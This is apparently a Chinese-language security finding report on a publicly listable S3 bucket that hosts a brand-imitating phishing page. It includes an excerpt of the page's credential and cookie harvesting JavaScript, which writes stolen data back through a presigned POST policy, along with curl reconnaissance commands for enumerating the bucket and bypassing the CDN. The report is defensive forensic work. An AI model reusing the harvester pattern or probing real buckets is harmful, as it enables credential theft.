# S3 桶匿名列举 → 桶内仿品牌钓鱼页 + 预签名 POST 回写凭据

## 1. 定性与结论

目标品牌自有域名 `<brand-cdn>.example.com` 实际是 AWS S3 桶（区域 eu-central-1），桶策略对匿名主体开放 `s3:ListBucket`。匿名枚举出 24 个对象，除 7 个 APK 构建包外，还存在一套投放中的钓鱼套件：

```
Mozzart-v3.apk
Mozzart-beta.apk
MozzartMAK.apk
MozzartMT.apk
GermaniaAndroid.apk
wolfgang-srbija-release.apk
i635/Mozzart-v3.apk
i635/index.html                              <- 仿品牌登录页
i635/cap-<uuid>.json  × 17                    <- 采集到的受害者数据回写件
```

`i635/index.html`（3813 字节）标题为「Mozzart Bet — Sigurna sesija」，内含伪造登录表单 `<input id="u">` / `<input id="p">`，采集 `location.href`、`referrer`、`navigator.userAgent`、`document.cookie`、`localStorage`、`sessionStorage`、`screen`、时区，然后用页面内**硬编码的预签名 POST 策略**回写同桶：

```js
var I598 = {
  url: "https://s3.eu-central-1.amazonaws.com/<bucket>/",
  fields: {
    "x-amz-credential": "AKIA<REDACTED>/20261103/eu-central-1/s3/aws4_request",
    "policy": "<REDACTED base64 policy, expiration 2026-11-10T19:07:16Z>",
    "x-amz-signature": "<REDACTED>"
  }
};
function pv(){ /* 取 #u/#p */ s.form = {u:u, p:p}; send(s); }
function export(){ /* cookie + ls + ss + screen + tz */ }
```

结论：桶匿名可列举本身是信息暴露；桶内托管钓鱼页 + 预签名写通道 + 页面泄露 AccessKeyId，构成完整的凭据收割链路，定级 high。

## 2. 前置条件

- 无需任何认证，公网可达。
- `s3.eu-central-1.amazonaws.com:443` 可直连（有代理时 `--noproxy '*'`）。
- 目标自定义域名可能被 CDN 前置，path-style 直连桶 endpoint 可绕过。

## 3. 复现步骤

### 3.1 匿名 ListBucket 定性

```bash
curl -sk --noproxy '*' -D - "https://cdnapk.example.com/?list-type=2&max-keys=1000"
```

响应：

```http
HTTP/2 200
content-type: application/xml

<ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
  <Name>cdnapk.example.com</Name>
  <Prefix></Prefix>
  <MaxKeys>1000</MaxKeys>
  <IsTruncated>false</IsTruncated>
  <Contents><Key>Mozzart-v3.apk</Key>...</Contents>
  <Contents><Key>i635/index.html</Key>...</Contents>
  <Contents><Key>i635/cap-<uuid>.json</Key>...</Contents>
</ListBucketResult>
```

### 3.2 path-style 直读桶内页面（绕过前置）

```bash
curl -sk --noproxy '*' -D - \
  "https://s3.eu-central-1.amazonaws.com/cdnapk.example.com/i635/index.html"
```

`HTTP/1.1 200`，`size=3813`，`<title>Mozzart Bet — Sigurna sesija</title>`，grep 命中 `x-amz-credential` / `policy` / `x-amz-signature` / `document.cookie` / `localStorage`。

### 3.3 公开构建包

```bash
curl -skI --noproxy '*' \
  "https://s3.eu-central-1.amazonaws.com/cdnapk.example.com/Mozzart-beta.apk"
```

```http
HTTP/1.1 200
content-type: application/vnd.android.package-archive
content-length: 65992484
etag: "6b35095ed4abb69c521a82be12c12f61-4"
```

### 3.4 采集件可读性判定

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "https://s3.eu-central-1.amazonaws.com/cdnapk.example.com/i635/cap-13113577-ac71-439c-bfa9-ceed519b1974.json"
```

演练环境返回 `AccessDenied`（对象私有）——但键名、802/817 字节大小、`LastModified` 集中在 2026-11-03 19:09 的事实已在列举结果中全部可见，足以证明采集通道产出了 17 份样本。

## 4. 判据速查

| 现象 | 判定 |
|---|---|
| `GET /?list-type=2` 200 + `<ListBucketResult>` | 匿名 ListBucket 开放 |
| 自定义域名 403 但 path-style 200 | CDN 前置，桶本体未受限 |
| 桶内 html 含 `x-amz-credential`+`policy`+`x-amz-signature` | 存在匿名预签名写通道，页面为采集器 |
| 表单 `#u`/`#p` + `document.cookie`/`localStorage`/`screen` | 凭据+会话收割页 |
| `cap-*.json` 键名 UUID、时间高度集中 | 已有受害者数据落桶（正文勿取） |
| `.apk` 200 + `content-type: application/vnd.android.package-archive` | 构建包公开分发 |

## 5. 失败/误判排查

- 返回 HTML 而非 XML → 打到了 CDN，不是桶；用 `dig +short <host>` 找 `*.s3.amazonaws.com`。
- `AccessDenied` 且 path-style 也 403 → list 关闭，仅可试 `HEAD /<key>` 探对象读权限。
- 桶在别的 region → 从 `x-amz-bucket-region` 头取，换 `s3.<region>.amazonaws.com`。
- `InvalidArgument: max-keys` → 降到 1000，用 `continuation-token` 翻页到 `IsTruncated=false`。
- `policy` expiration 已过 → 回写通道失效，但品牌滥用事实仍成立（对象与页面都在）。

## 6. 取证边界

- `cap-*.json` 是真实用户凭据，只记录键名/UUID/大小/时间，正文与本地不留存。
- AccessKeyId、policy、signature 在本记录中已脱敏为 `<REDACTED>`，复现时从目标页面自行提取。
- 桶属主需与品牌确认（自建分发 vs 外包 APK 分发商用同一桶），决定是 IAM 轮换还是关桶。